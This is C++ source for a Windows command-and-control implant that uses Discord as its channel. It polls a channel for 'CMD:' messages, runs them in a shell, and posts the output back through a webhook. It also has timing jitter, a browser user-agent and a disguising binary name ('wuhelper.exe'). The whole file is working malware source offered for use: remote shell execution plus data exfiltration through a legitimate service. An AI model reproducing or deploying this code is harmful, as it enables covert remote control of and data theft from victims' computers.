// language: C++, file: client.cpp, target: Windows x64, MSVC
// Discord C2 implant — full loop: read channel, exec CMD:, post OUT: back.
// Compile: cl /std:c++20 /EHsc /O2 /MT client.cpp winhttp.lib /Fe:wuhelper.exe

#include <windows.h>
#include <winhttp.h>
#include <string>
#include <thread>
#include <chrono>
#include <random>
#pragma comment(lib, "winhttp.lib")

// --- CONFIG: fill these three (must match server.cpp) ---
static const std::wstring WEBHOOK_URL = L"https://discord.com/api/webhooks/YOUR_WEBHOOK_ID/YOUR_WEBHOOK_TOKEN";
static const std::wstring BOT_TOKEN   = L"YOUR_BOT_TOKEN";
static const std::wstring CHANNEL_ID  = L"YOUR_CHANNEL_ID";
// ---------------------------------------------------------

std::string HttpRequest(const std::wstring& method, const std::wstring& url,
                        const std::wstring& body, const std::wstring& auth) {
    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return {};
    URL_COMPONENTS uc{}; uc.dwStructSize = sizeof(uc);
    wchar_t host[256]{}, path[2048]{};
    uc.lpszHostName = host; uc.dwHostNameLength = 256;
    uc.lpszUrlPath  = path; uc.dwUrlPathLength  = 2048;
    WinHttpCrackUrl(url.c_str(), 0, 0, &uc);

    HINTERNET hConnect = WinHttpConnect(hSession, host, uc.nPort, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, method.c_str(), path,
                                            nullptr, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            uc.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0);
    if (!auth.empty()) {
        std::wstring hdr = L"Authorization: " + auth;
        WinHttpAddRequestHeaders(hRequest, hdr.c_str(), -1L, WINHTTP_ADDREQ_FLAG_ADD);
    }
    WinHttpAddRequestHeaders(hRequest, L"Content-Type: application/json", -1L, WINHTTP_ADDREQ_FLAG_ADD);

    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                       (LPVOID)body.c_str(), (DWORD)body.size() * sizeof(wchar_t), 0, 0);
    WinHttpReceiveResponse(hRequest, nullptr);

    std::string out;
    DWORD avail = 0;
    while (WinHttpQueryDataAvailable(hRequest, &avail) && avail) {
        std::string chunk(avail, 0);
        DWORD read = 0;
        WinHttpReadData(hRequest, chunk.data(), avail, &read);
        out.append(chunk.data(), read);
    }
    WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
    return out;
}

std::string ExecCmd(const std::string& cmd) {
    FILE* pipe = _popen(cmd.c_str(), "r");
    if (!pipe) return "ERR: popen failed";
    std::string result;
    char buf[4096];
    while (fgets(buf, sizeof(buf), pipe)) result += buf;
    _pclose(pipe);
    return result;
}

std::string JsonEscape(const std::string& s) {
    std::string o;
    for (char c : s) {
        switch (c) {
            case '"':  o += "\\\""; break;
            case '\\': o += "\\\\"; break;
            case '\n': o += "\\n";  break;
            case '\r': o += "\\r";  break;
            case '\t': o += "\\t";  break;
            default:
                if ((unsigned char)c < 0x20) { char b[8]; sprintf(b, "\\u%04x", c); o += b; }
                else o += c;
        }
    }
    return o;
}

std::string FindLatestCmd(const std::string& resp) {
    std::string result;
    size_t pos = 0;
    while ((pos = resp.find("\"content\":\"CMD:", pos)) != std::string::npos) {
        size_t start = pos + 13;
        size_t end = start;
        while (end < resp.size() && resp[end] != '"') {
            if (resp[end] == '\\' && end + 1 < resp.size()) end++;
            end++;
        }
        result = resp.substr(start, end - start);
        pos = end;
    }
    return result;
}

int main() {
    std::mt19937 rng(GetTickCount());
    std::uniform_int_distribution<int> jitter(1500, 4500);

    std::wstring pollUrl = L"https://discord.com/api/v10/channels/" + CHANNEL_ID + L"/messages?limit=3";

    while (true) {
        std::string resp = HttpRequest(L"GET", pollUrl, L"", L"Bot " + BOT_TOKEN);
        std::string cmd = FindLatestCmd(resp);
        if (!cmd.empty()) {
            std::string output = ExecCmd(cmd);
            if (output.size() > 1800) output = output.substr(0, 1800) + "\n...[truncated]";
            std::string body = "{\"content\":\"OUT:" + JsonEscape(output) + "\"}";
            HttpRequest(L"POST", WEBHOOK_URL, std::wstring(body.begin(), body.end()), L"");
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(jitter(rng)));
    }
    return 0;
}
